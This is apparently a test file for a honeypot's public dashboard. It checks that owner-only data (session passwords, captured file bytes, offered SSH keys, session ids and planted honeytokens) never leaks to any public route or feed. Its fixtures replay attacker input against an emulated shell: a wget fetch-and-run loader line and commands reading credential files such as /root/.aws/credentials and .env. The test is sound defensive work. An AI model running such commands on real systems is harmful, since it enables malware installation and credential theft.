"""Stage97: what the new recording keeps is the owner's, and none of it reaches a public route.

A database is filled through the real funnel with new-style rows (events that carry a session id, a
sequence number, typing statistics, a loader family, a device persona and artifact metadata; an offered
SSH public key; session rows; collapsed command lines; kept files). Then every GET route of the site and
every feed file is fetched, and every link those pages name is followed. The pages must still render, and
five things must appear in no response: a password kept only on a session row, the bytes of a kept file,
a command line kept only in cmd_repeats, an offered public key, and a session id.

Every address is a documentation address. Nothing a test sends is run."""
from __future__ import annotations

import asyncio
import base64
import hashlib
import ipaddress
import json
import os
import re
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from fastapi.testclient import TestClient

from uninvited import __main__ as main_mod
from uninvited import app as webapp
from uninvited import honeytrap, linuxshell, listeners
from uninvited.app import Hub, build_app
from uninvited.core import Config, Conn, Knock, Ledger, ShellGate, artifact_list
from uninvited.feeds import FeedCache
from uninvited.store import SCHEMA, Store

ROOT = Path(__file__).resolve().parent.parent
PKG = ROOT / "uninvited"
VISITORS = ("203.0.113.71", "203.0.113.72", "198.51.100.73", "192.0.2.74")

# Values that exist in the owner-only tables and nowhere else.
SESSION_PASSWORD = "Zq9-session-row-only-51873"
KEY_BLOB = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519\x00\x00\x00 " + hashlib.sha256(b"stage97 key").digest()).decode()
FILE_TEXT = "ZZ-kept-file-bytes-88213"
FILE_BYTES = b"\x7fELF\x01\x01\x01\x00" + bytes(8) + b"\x02\x00\x28\x00" + FILE_TEXT.encode() + b"\x00\xff\xfe"
COLLAPSED_LINE = "echo only-in-cmd-repeats-66120"

# The planted values made per visitor: a fixed install secret for these tests, and an address the owner hides.
INSTALL_SECRET = bytes(range(101, 133))
HIDDEN = "203.0.113.200"

OWNER_TABLES = ("sessions", "cmd_repeats", "artifacts", "tallies")
OWNER_READERS = ("session", "sessions_for", "session_events", "cmd_repeats", "artifact", "artifacts", "health",
                 "session_write", "keep_artifact")
# New keys of a stored event that are the owner's (how a line was typed, the hash of an output, the
# connection id and its counter, the offered key, the algorithm lists behind a fingerprint).
OWNER_KEYS = ("sid", "seq", "typing", "out_sha", "out_len", "pubkey", "pubkeys", "hassh_algorithms", "ja3_text")

LOADER = ("enable", "sh", "/bin/busybox ECCHI", "/bin/busybox cat /proc/cpuinfo",
          "cd /tmp; wget http://198.51.100.200/bins/arm7 -O .a; chmod 777 .a; ./.a", "uname -a", "id")


DOC_NETS = [ipaddress.ip_network(n) for n in ("192.0.2.0/24", "198.51.100.0/24", "203.0.113.0/24")]
_IS_GLOBAL = ipaddress.IPv4Address.is_global


def doc_addresses_are_public():
    """The site publishes only global addresses, and a test may only use documentation addresses. For
    these tests the three documentation networks count as global, so the seeded visitors get their pages,
    their campaign and their feed lines, and the check runs over a site with something on it."""
    return mock.patch.object(ipaddress.IPv4Address, "is_global",
                             property(lambda self: _IS_GLOBAL.fget(self) or any(self in n for n in DOC_NETS)))


class Geo:
    def lookup(self, ip):
        return {"iso": "NL", "country": "Netherlands", "asn": 64500, "isp": "Example Hosting BV"}

    def nowhere(self):
        return {}


class Classifier:
    async def classify(self, ip):
        return {"kind": "attack", "label": None, "rdns": None, "confirmed": False}


def seed(store: Store, hub: Hub) -> dict:
    """Fill the store the way the decoys do, through make_emit. -> what was written, for the checks."""
    ledger = Ledger()
    gate = ShellGate.from_cfg(None)
    telnet = listeners.TelnetListener({"port": 23}, None, asyncio.Semaphore(1))
    sids: list[str] = []

    async def go() -> None:
        emit = main_mod.make_emit(store, Geo(), Classifier(), hub, gate=gate, ledger=ledger)
        for n, ip in enumerate(VISITORS):
            # A Telnet session on a small device: login, a loader's lines, one line repeated past the gate.
            conn = Conn("TNET", ip, 40000 + n, ledger)
            sids.append(conn.sid)
            login = Knock(proto="TNET", ip=ip, port=conn.port, username="root", password="123456",
                          lines=[("login", "accepted, shell opened")], detail={"login": "accepted", "emulated": "linux-shell"})
            await emit(conn.stamp(login))
            sess = linuxshell.SESSIONS.get(ip, "root", "telnet", time.time())
            conn.open(user="root", password=SESSION_PASSWORD, auth="password", login_ok=True,
                      persona=sess.persona.name, arch=sess.persona.arch)
            for line in LOADER + ("start",) * 9:
                step = linuxshell.shell(line, sess)
                conn.commands += 1
                if step.get("family"):
                    conn.family = step["family"]
                typing = {"keys": len(line), "ms_total": 0, "gap_ms_median": 0, "gap_ms_max": 0, "backspaces": 0,
                          "paste": True, "ctrl_c": 0}
                await emit(conn.stamp(telnet.command_knock(ip, conn.port, sess, step, typing=typing)))
            # A file the visitor left: its bytes ride on the event, its metadata in the detail.
            step = linuxshell.shell("chmod +x /tmp/.kept", sess)
            k = telnet.command_knock(ip, conn.port, sess, step)
            k.artifacts = artifact_list([{"path": "/tmp/.kept", "data": FILE_BYTES, "kind": "elf", "arch": "arm", "how": "chmod"}])
            k.detail["artifacts"] = [{"path": "/tmp/.kept", "sha256": hashlib.sha256(FILE_BYTES).hexdigest(),
                                      "size": len(FILE_BYTES), "kind": "elf", "arch": "arm"}]
            await emit(conn.stamp(k))
            conn.commands += 1
            conn.close("client_closed")

            # An SSH connection from the same address: a public key offered and refused, then a typed command.
            link = Conn("SSH", ip, 50000 + n, ledger)
            sids.append(link.sid)
            pubkey = {"type": "ssh-ed25519", "sha256": "SHA256:" + "A" * 43, "bits": 256, "key": KEY_BLOB}
            offered = Knock(proto="SSH", ip=ip, port=link.port, username="root", password="<ssh-ed25519 0123456789abcdef>",
                            lines=[("client", "SSH-2.0-Go"), ("auth", "publickey"), ("key", "ssh-ed25519 SHA256:" + "A" * 43)],
                            detail={"client_version": "SSH-2.0-Go", "auth_method": "publickey", "hassh": "a" * 32,
                                    "hassh_algorithms": "curve25519-sha256;aes128-ctr;hmac-sha2-256;none", "pubkey": pubkey},
                            hassh="a" * 32)
            await emit(link.stamp(offered))
            link.open(user="root", password=SESSION_PASSWORD, auth="password", login_ok=True, client="SSH-2.0-Go",
                      hassh="a" * 32, persona="ubuntu-mail", arch="x86_64")
            link.note(term="xterm", cols=80, rows=24, extra={"request": "shell", "pubkeys": [{"type": "ssh-ed25519"}]})
            box = linuxshell.SESSIONS.get(ip, "root", "ssh", time.time())
            for line in ("uname -a", "cat /etc/passwd", "nproc"):
                step = linuxshell.shell(line, box)
                entry = telnet.command_knock(ip, link.port, box, step).detail
                entry.update({"client_version": "SSH-2.0-Go", "hassh": "a" * 32, "request": "shell",
                              "hassh_algorithms": "curve25519-sha256;aes128-ctr;hmac-sha2-256;none"})
                cmd = Knock(proto="SSH", ip=ip, port=link.port, username="root", lines=[("shell", line)], detail=entry,
                            hassh="a" * 32)
                await emit(link.stamp(cmd))
                link.commands += 1
            link.close("exit")

    asyncio.run(go())
    # A line that is only counted (it never became an event), and a file found at a session's close.
    only = Knock(proto="TNET", ip=VISITORS[0], port=40000, username="root", lines=[("shell", COLLAPSED_LINE)],
                 detail={"shell": [{"cmd": COLLAPSED_LINE, "out": "", "honey": False, "prompt": "#", "fetch": [],
                                    "persist": [], "reuse": False}], "emulated": "linux-shell"})
    only.sid = sids[0]
    store.collapse(only, "per_minute")
    store.flush(ledger)
    return {"sids": sids}


def seed_plants(store: Store, hub: Hub) -> dict:
    """Planted values read and brought back, through the same funnel: one visitor and a hidden address each
    read files, and another visitor presents what they read (a login, a typed command, a request). The two
    visitors are outside the hidden address's /24, which is hidden as a whole."""
    ledger = Ledger()
    telnet = listeners.TelnetListener({"port": 23}, None, asyncio.Semaphore(1))
    reader, user = VISITORS[2], VISITORS[3]

    async def go() -> None:
        emit = main_mod.make_emit(store, Geo(), Classifier(), hub, hidden=frozenset({HIDDEN}),
                                  gate=ShellGate.from_cfg(None), ledger=ledger)
        for n, (ip, lines) in enumerate(((reader, ("cat /var/www/app/.env", "cat /root/.aws/credentials", "cat /etc/postfix/sasl_passwd")),
                                         (HIDDEN, ("cat /root/backup.sh",)))):
            link = Conn("SSH", ip, 51000 + n, ledger)
            link.open(user="root", password="123456", auth="password", login_ok=True, persona="ubuntu-mail", arch="x86_64")
            box = linuxshell.SESSIONS.get(ip, "root", "ssh", time.time())
            for line in lines:
                entry = telnet.command_knock(ip, link.port, box, linuxshell.shell(line, box)).detail
                await emit(link.stamp(Knock(proto="SSH", ip=ip, port=link.port, username="root", lines=[("shell", line)], detail=entry)))
                link.commands += 1
            link.close("exit")
        mail, key = honeytrap.issue("mail password", reader), honeytrap.issue("AWS secret key", reader)
        hidden_pw = honeytrap.issue("backup password", HIDDEN)
        link = Conn("SSH", user, 51010, ledger)
        for name, pw in (("notify", mail), ("backup", hidden_pw)):
            await emit(link.stamp(Knock(proto="SSH", ip=user, port=link.port, username=name, password=pw,
                                        lines=[("client", "SSH-2.0-Go"), ("auth", "password")],
                                        detail={"client_version": "SSH-2.0-Go", "auth_method": "password"})))
        link.open(user="notify", password=mail, auth="password", login_ok=True, persona="ubuntu-mail", arch="x86_64")
        box = linuxshell.SESSIONS.get(user, "root", "ssh", time.time())
        line = f"AWS_SECRET_ACCESS_KEY='{key}' aws s3 ls"
        entry = telnet.command_knock(user, link.port, box, linuxshell.shell(line, box)).detail
        await emit(link.stamp(Knock(proto="SSH", ip=user, port=link.port, username="root", lines=[("shell", line[:200])], detail=entry)))
        link.close("exit")
        raw = b"GET /login?token=" + key.encode() + b" HTTP/1.1\r\nHost: stage97.example.net\r\nX-Api-Key: " + mail.encode() + b"\r\n\r\n"
        web = Knock(proto="HTTP", ip=user, port=51011, lines=[("path", "/login?token=" + key)],
                    detail={"method": "GET", "path": "/login?token=" + key, "headers": {"x-api-key": mail}})
        web.raw = raw
        await emit(Conn("HTTP", user, 51011, ledger).stamp(web))

    asyncio.run(go())
    store.flush(ledger)
    return {"reader": reader, "user": user}


def make_site(detections: bool = False, plants: bool = False):
    linuxshell.SESSIONS.items.clear()
    db = os.path.join(tempfile.mkdtemp(), "public.db")
    raw = {"database": db, "site": {"url": "stage97.example.net"},
           "services": [{"proto": "SSH", "port": 22}, {"proto": "TNET", "port": 23}]}
    if detections:
        raw["feeds"] = {"detections": True, "detections_min_sources": 2}
    if plants:
        raw["dashboard"] = {"hide": [HIDDEN]}
    cfg = Config(raw)
    store = Store(db)
    hub = Hub(cfg, store)
    if plants:
        honeytrap.arm(INSTALL_SECRET, store)     # the caller disarms
    facts = seed(store, hub)
    if plants:
        facts.update(seed_plants(store, hub))
    feeds = FeedCache(db)
    feeds.refresh()
    app = build_app(cfg, store, hub, feeds)
    feeds.refresh()                          # again: build_app is what switches the detection files on
    linuxshell.SESSIONS.items.clear()
    return TestClient(app), store, feeds, app, facts


def crawl(client: TestClient, app, feeds, limit: int = 600) -> dict[str, tuple[int, bytes, str]]:
    """Every GET route without a parameter, every feed file, the per-address routes for each seeded
    visitor, and then every same-site link any HTML or JSON answer names."""
    todo: list[str] = []
    for route in app.routes:
        path = getattr(route, "path", "")
        if "GET" in (getattr(route, "methods", None) or ()) and "{" not in path:
            todo.append(path)
    todo += [f"/feed/{name}" for name in sorted(feeds.names)]
    for ip in VISITORS:
        todo += [f"/ip/{ip}", f"/api/host/{ip}/timeline", f"/api/lookup?ip={ip}", f"/search?q={ip}", f"/search.json?q={ip}"]
    todo += ["/api/feed?limit=500", "/search?q=busybox", "/search.json?q=start", "/api/screen?machine=mail",
             "/api/timeline?hours=24", "/week.json"]
    seen: dict[str, tuple[int, bytes, str]] = {}
    campaigns: set[str] = set()
    webapp._lookup_hits.clear()              # the per-minute lookup budget is shared by every site of this process
    while todo and len(seen) < limit:
        path = todo.pop(0)
        if path in seen or path.startswith("/static/") or "{" in path:
            continue
        r = client.get(path)
        kind = r.headers.get("content-type", "")
        seen[path] = (r.status_code, r.content, kind)
        if r.status_code != 200 or not kind.startswith(("text/html", "application/json")):
            continue
        for link in re.findall(r'(?:href|src|action)="(/[^"#]*)"', r.text) + re.findall(r'"(/(?:ip|campaign|exploit|case|api|week|card|feed)/[^"\\ ]*)"', r.text):
            link = link.replace("&amp;", "&")
            if link not in seen and not link.startswith(("/static/", "//")):
                todo.append(link)
        for cid in set(re.findall(r"\bC-\d{4,}\b", r.text)) - campaigns:
            campaigns.add(cid)
            todo += [f"/campaign/{cid}", f"/api/campaign/{cid}", f"/api/campaign/{cid}/timeline"]
    return seen


def json_keys(value, found: set) -> set:
    if isinstance(value, dict):
        for k, v in value.items():
            found.add(k)
            json_keys(v, found)
    elif isinstance(value, list):
        for v in value:
            json_keys(v, found)
    return found


class NothingNewIsPublicTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        with doc_addresses_are_public():
            cls.client, cls.store, cls.feeds, cls.app, cls.facts = make_site()
            cls.pages = crawl(cls.client, cls.app, cls.feeds)

    @classmethod
    def tearDownClass(cls):
        cls.store.close()

    def test_the_seed_is_what_it_claims_to_be(self):
        s = self.store
        self.assertEqual(s._one("SELECT COUNT(*) AS n FROM sessions WHERE password = ?", (SESSION_PASSWORD,))["n"], 2 * len(VISITORS))
        self.assertEqual(s.artifact(hashlib.sha256(FILE_BYTES).hexdigest(), data=True)["data"], FILE_BYTES)
        self.assertIn(FILE_TEXT, s.artifact(hashlib.sha256(FILE_BYTES).hexdigest())["strings"])
        self.assertTrue(any(r["cmd"] == COLLAPSED_LINE for r in s.cmd_repeats()))
        self.assertTrue(any(r["cmd"] == "start" and r["count"] == 4 for r in s.cmd_repeats(VISITORS[0])))
        self.assertEqual(s._one("SELECT COUNT(*) AS n FROM knocks WHERE detail LIKE ?", (f"%{COLLAPSED_LINE}%",))["n"], 0)
        self.assertGreater(s._one("SELECT COUNT(*) AS n FROM knocks WHERE detail LIKE ?", (f"%{KEY_BLOB}%",))["n"], 0)
        step = json.loads(s._one("SELECT detail FROM knocks WHERE proto = 'TNET' AND detail LIKE '%busybox ECCHI%' LIMIT 1")["detail"])
        self.assertEqual(step["shell"][0]["family"], "ECCHI")
        self.assertIn(step["shell"][0]["persona"], {p.name for p in linuxshell.EMBEDDED})
        for key in ("sid", "seq"):
            self.assertIn(key, step)
        for key in ("typing", "out_sha", "out_len", "rc", "known", "arch"):
            self.assertIn(key, step["shell"][0])
        self.assertEqual(s._one("SELECT COUNT(*) AS n FROM knocks WHERE sid IS NULL")["n"], 0)
        health = s.health()
        self.assertEqual(health["collapsed"]["total"]["count"], 4 * len(VISITORS) + 1)

    def test_the_pages_still_render_with_new_style_rows(self):
        self.assertGreater(len(self.pages), 150)
        for path in ("/", "/live", "/consoles", "/consoles/sessions", "/intel", "/intel/visitors", "/intel/campaigns",
                     "/intel/credentials", "/intel/malware", "/data", "/trust", "/trust/receipts", "/week", "/api/stats",
                     "/api/feed", "/api/campaigns/v2", "/api/funnel", "/api/screen", "/api/shell-now", "/feed/index.json",
                     "/feed/status.json", "/report/latest", *(f"/ip/{ip}" for ip in VISITORS)):
            self.assertIn(path, self.pages, path)
            self.assertEqual(self.pages[path][0], 200, path)
        broken = sorted(p for p, (code, _b, _k) in self.pages.items() if code >= 500)
        self.assertEqual(broken, [])
        # The visitors, their commands and their campaign are on the pages that show them, as before.
        for path in ("/consoles/sessions", "/feed/attackers-24h.txt", "/api/campaigns/v2", f"/ip/{VISITORS[0]}"):
            self.assertIn(VISITORS[0].encode(), self.pages[path][1], path)
        self.assertIn(b"busybox ECCHI", self.pages[f"/ip/{VISITORS[0]}"][1])
        self.assertIn(b"busybox ECCHI", self.pages["/api/campaigns/v2"][1])
        self.assertTrue(any(p.startswith("/campaign/C-") and code == 200 for p, (code, _b, _k) in self.pages.items()))
        self.assertTrue(any(p.startswith("/api/campaign/C-") and code == 200 for p, (code, _b, _k) in self.pages.items()))
        self.assertTrue(json.loads(self.pages["/api/feed?limit=500"][1]))
        # What was public before still is: the fingerprint of an offered key, and a tried password.
        self.assertIn(b"ssh-ed25519 SHA256:AAAA", self.pages["/api/feed?limit=500"][1])
        self.assertIn(b"123456", self.pages["/intel/credentials"][1])

    def test_no_response_carries_what_only_the_owner_tables_hold(self):
        secrets = {"a session row's password": SESSION_PASSWORD.encode(), "a kept file's bytes": FILE_BYTES,
                   "text from inside a kept file": FILE_TEXT.encode(), "an offered public key": KEY_BLOB.encode(),
                   "a line kept only in cmd_repeats": COLLAPSED_LINE.encode(),
                   "a kept file's bytes as hex": FILE_BYTES.hex().encode(),
                   "a kept file's bytes as base64": base64.b64encode(FILE_BYTES)}
        secrets.update({f"session id {sid}": sid.encode() for sid in self.facts["sids"]})
        for path, (_code, body, _kind) in self.pages.items():
            for what, value in secrets.items():
                self.assertNotIn(value, body, f"{what} in {path}")

    def test_no_json_answer_has_the_owner_only_keys(self):
        checked = 0
        for path, (code, body, kind) in self.pages.items():
            if code != 200 or "json" not in kind:
                continue
            try:
                keys = json_keys(json.loads(body), set())
            except ValueError:
                continue
            checked += 1
            self.assertEqual(sorted(keys & set(OWNER_KEYS)), [], path)
        self.assertGreater(checked, 30)

    def test_detection_files_are_not_served_unless_asked_for(self):
        for path, (code, _body, _kind) in self.pages.items():
            if path.startswith("/feed/detections/"):
                self.fail(f"{path} is listed with detections off")
        for name in ("sigma.yml", "suricata.rules", "yara.yar", "indicators.json"):
            self.assertEqual(self.client.get(f"/feed/detections/{name}").status_code, 404, name)


class NoIssuedValueIsPublicTests(unittest.TestCase):
    """Planted values are made per visitor. A value that was read and then presented is recorded (who it was
    made for, and that another address brought it back), and no response holds a value made for anybody, the
    install secret they are made from, or the address of a reader the owner hides."""

    @classmethod
    def setUpClass(cls):
        with doc_addresses_are_public():
            try:
                cls.client, cls.store, cls.feeds, cls.app, cls.facts = make_site(plants=True)
                cls.pages = crawl(cls.client, cls.app, cls.feeds)
            except BaseException:
                honeytrap.disarm()
                raise

    @classmethod
    def tearDownClass(cls):
        honeytrap.disarm()
        cls.store.close()

    def test_the_seed_recorded_who_read_what_came_back(self):
        s = self.store
        rows = [json.loads(r["detail"]) for r in s._all("SELECT detail FROM knocks WHERE ip = ? AND detail LIKE '%honey_reader%'",
                                                         (self.facts["user"],))]
        readers = {(d["honey_reader"]["ip"], d["honey_reader"]["same_address"]) for d in rows}
        self.assertEqual(readers, {(self.facts["reader"], False), (HIDDEN, False)})
        self.assertGreaterEqual(len(rows), 4)
        self.assertGreater(s._one("SELECT COUNT(*) AS n FROM plants")["n"], 4)
        self.assertEqual(s._one("SELECT COUNT(*) AS n FROM plants WHERE ip = ?", (HIDDEN,))["n"], 1)

    def test_the_pages_render_and_show_the_reuse_by_its_label(self):
        self.assertGreater(len(self.pages), 150)
        self.assertEqual(sorted(p for p, (code, _b, _k) in self.pages.items() if code >= 500), [])
        page = self.pages[f"/ip/{self.facts['user']}"]
        self.assertEqual(page[0], 200)
        self.assertIn(b"mail password", page[1])
        everything = b"\n".join(body for _code, body, _kind in self.pages.values())
        self.assertIn(b"shared-stolen-secret", everything)

    def test_no_response_carries_a_value_made_for_any_visitor(self):
        values = {honeytrap.issue(value, ip).encode() for ip in (*VISITORS, HIDDEN) for value, _label in honeytrap.FULL}
        self.assertGreater(len(values), 300)
        for path, (_code, body, _kind) in self.pages.items():
            self.assertNotIn(b"[planted:#", body, path)
            for value in values:
                self.assertNotIn(value, body, f"an issued value in {path}")

    def test_no_response_carries_the_install_secret(self):
        for secret in (INSTALL_SECRET, self.store.install_secret()):
            forms = (secret, secret.hex().encode(), secret.hex().upper().encode(), base64.b64encode(secret),
                     base64.urlsafe_b64encode(secret))
            for path, (_code, body, _kind) in self.pages.items():
                for form in forms:
                    self.assertNotIn(form, body, path)

    def test_a_hidden_readers_address_is_in_no_response(self):
        for path, (_code, body, _kind) in self.pages.items():
            self.assertNotIn(HIDDEN.encode(), body, path)
        self.assertEqual(self.client.get(f"/ip/{HIDDEN}").status_code, self.client.get("/ip/203.0.113.250").status_code)


class NoRouteReadsTheOwnerTablesTests(unittest.TestCase):
    """The same thing from the source: outside the store, nothing that serves a page or a feed names the
    owner-only tables or calls the methods that read them."""

    # Modules that may: the store itself and what writes through it. None of them serves a response.
    WRITERS = {"store.py", "core.py", "__main__.py", "listeners.py", "potlisteners.py", "ssh_pot.py"}

    def sources(self) -> dict[str, str]:
        return {p.name: p.read_text(encoding="utf-8") for p in sorted(PKG.glob("*.py"))}

    def test_the_tables_exist_under_these_names(self):
        for table in OWNER_TABLES:
            self.assertIn(f"CREATE TABLE IF NOT EXISTS {table} ", SCHEMA)
        for name in OWNER_READERS:
            self.assertTrue(callable(getattr(Store, name)), name)

    def test_no_page_feed_or_route_module_reads_them(self):
        table_sql = re.compile(r"\b(?:FROM|JOIN|INTO|UPDATE)\s+(?:{})\b".format("|".join(OWNER_TABLES)), re.I)
        reader = re.compile(r"\bstore\.(?:{})\(".format("|".join(OWNER_READERS)))
        for name, src in self.sources().items():
            if name in self.WRITERS or name == "detections.py":
                continue
            self.assertIsNone(table_sql.search(src), name)
            self.assertIsNone(reader.search(src), name)
            self.assertNotIn("sessions.password", src, name)

    def test_app_routes_never_touch_them(self):
        src = (PKG / "app.py").read_text(encoding="utf-8")
        self.assertGreater(len(re.findall(r"@app\.(?:get|post|api_route|websocket)\(", src)), 60)
        for word in (*OWNER_TABLES[1:], "session_events", "sessions_for", "keep_artifact", "store.health", "pubkey",
                     "store.session("):
            self.assertNotIn(word, src, word)
        self.assertIsNone(re.search(r"\b(?:FROM|JOIN)\s+sessions\b", src, re.I))

    def test_the_detection_files_read_no_bytes_no_passwords_and_no_keys(self):
        """detections.py is the one reader outside the store, and it is off unless feeds.detections is true.
        It may read the hash, size, kind and printable strings of a kept file and the text of collapsed
        command lines (the same lines the first few stored rows already hold). Never the bytes, a session
        row or a key."""
        src = (PKG / "detections.py").read_text(encoding="utf-8")
        self.assertIsNone(re.search(r"\b(?:FROM|JOIN)\s+(?:sessions|tallies)\b", src, re.I))
        cols = re.search(r'cols = \[c for c in \(([^)]*)\)\s*if c in tables\["artifacts"\]\]', src)
        self.assertIsNotNone(cols)
        self.assertNotIn('"data"', cols.group(1))
        self.assertIn("SELECT ip, cmd, ", src)
        for word in ("password", "pubkey", "SELECT *"):
            self.assertNotIn(word, src, word)


class DetectionsOnTests(unittest.TestCase):
    """With feeds.detections: true the four files are served, and still hold no password, key, session id
    or file bytes."""

    @classmethod
    def setUpClass(cls):
        with doc_addresses_are_public():
            cls.client, cls.store, cls.feeds, cls.app, cls.facts = make_site(detections=True)

    @classmethod
    def tearDownClass(cls):
        cls.store.close()

    def test_served_and_clean(self):
        for name in ("sigma.yml", "suricata.rules", "yara.yar", "indicators.json"):
            r = self.client.get(f"/feed/detections/{name}")
            self.assertEqual(r.status_code, 200, name)
            for what, value in (("password", SESSION_PASSWORD.encode()), ("key", KEY_BLOB.encode()),
                                ("bytes", FILE_BYTES), ("hex", FILE_BYTES.hex().encode())):
                self.assertNotIn(value, r.content, f"{what} in {name}")
            for sid in self.facts["sids"]:
                self.assertNotIn(sid.encode(), r.content, name)


if __name__ == "__main__":
    unittest.main()
